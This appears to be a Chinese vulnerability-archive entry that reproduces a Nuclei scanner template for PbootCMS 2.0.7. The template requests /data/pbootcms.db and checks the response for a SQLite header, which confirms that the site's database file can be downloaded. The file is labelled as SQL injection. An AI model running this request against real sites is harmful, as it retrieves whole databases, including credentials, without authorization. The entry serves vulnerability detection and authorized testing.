---
title: 'pbootcms-database-file-download: PbootCMS 2.0.7 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: pbootcms
product: PbootCMS 2.0.7
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pbootcms-database-file-download.yaml
biupoc_url: https://poc.biu.life/ti/J0m91CBfnDoOkzzpWFmhbQ4t76CIoroicwPVNe7CTd1DMLhqv132Q_9M7WuuJJBGlvOiUC-8WVn3SjDN3cXR00HyqaFT7AG4DalFnPz7pG0bkfVXDA
references:
- https://github.com/chaitin/xray/commits?after=aee9f9cecc3d49a1842a33c38b96af35a7d90168+69
- https://h0ny.github.io/posts/%E6%97%A0%E9%97%B4%E8%AE%A1%E5%88%92-Endless-%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83/
- https://cve.imfht.com/poc_detail/6eb5e0d80d0984edb308365340cd36ca46b5ab92
- https://natro92.fun/posts/3731c1f5/
- https://gist.github.com/lbr77/50c57ed8d778a3a0bc4fbb57172d4c23
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/PbootCMS/PbootCMS%20v2.0.7%20%E9%BB%98%E8%AE%A4%E6%95%B0%E6%8D%AE%E5%BA%93%E4%B8%8B%E8%BD%BD
- https://kath4rs1s.github.io/2020/09/16/PbootCMS-2-0-7/
- https://vulners.com/search/vendors/pbootcms/products/pbootcms
- https://app.opencve.io/cve/?vendor=pbootcms
- https://bbs.kanxue.com/thread-284985.htm
---

# pbootcms-database-file-download: PbootCMS 2.0.7 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/J0m91CBfnDoOkzzpWFmhbQ4t76CIoroicwPVNe7CTd1DMLhqv132Q_9M7WuuJJBGlvOiUC-8WVn3SjDN3cXR00HyqaFT7AG4DalFnPz7pG0bkfVXDA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PbootCMS 2.0.7
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PbootCMS 2.0.7 contains a SQL injection vulnerability via pbootcms.db. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: pbootcms-database-file-download

info:
  name: PbootCMS 2.0.7 - SQL Injection
  author: ritikchaddha
  severity: critical
  description: PbootCMS 2.0.7 contains a SQL injection vulnerability via pbootcms.db.  An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://xz.aliyun.com/t/7628
    - https://www.cnblogs.com/0daybug/p/12786036.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
  metadata:
    max-request: 1
  tags: pbootcms,db,exposure,database,sqlite,sqli,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/data/pbootcms.db"

    max-size: 20000

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "PbootCMS"
          - "SQLite format 3"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402206653ccef1c337763215dcdb39a12b5ad95f4ab49a148984b86b8bafae1638b8802207cc44a20120f682fc52044fdafbce5ad30d848aa809a2ed0c91a92ad45215946:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pbootcms-database-file-download-pbootcms-2-0-7-sql-injection.yaml`](../../pocs/2025/2025_pbootcms-database-file-download-pbootcms-2-0-7-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pbootcms-database-file-download.yaml
- https://github.com/chaitin/xray/commits?after=aee9f9cecc3d49a1842a33c38b96af35a7d90168+69
- https://h0ny.github.io/posts/%E6%97%A0%E9%97%B4%E8%AE%A1%E5%88%92-Endless-%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83/
- https://cve.imfht.com/poc_detail/6eb5e0d80d0984edb308365340cd36ca46b5ab92
- https://natro92.fun/posts/3731c1f5/
- https://gist.github.com/lbr77/50c57ed8d778a3a0bc4fbb57172d4c23
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/PbootCMS/PbootCMS%20v2.0.7%20%E9%BB%98%E8%AE%A4%E6%95%B0%E6%8D%AE%E5%BA%93%E4%B8%8B%E8%BD%BD
- https://kath4rs1s.github.io/2020/09/16/PbootCMS-2-0-7/
- https://vulners.com/search/vendors/pbootcms/products/pbootcms
- https://app.opencve.io/cve/?vendor=pbootcms
- https://bbs.kanxue.com/thread-284985.htm
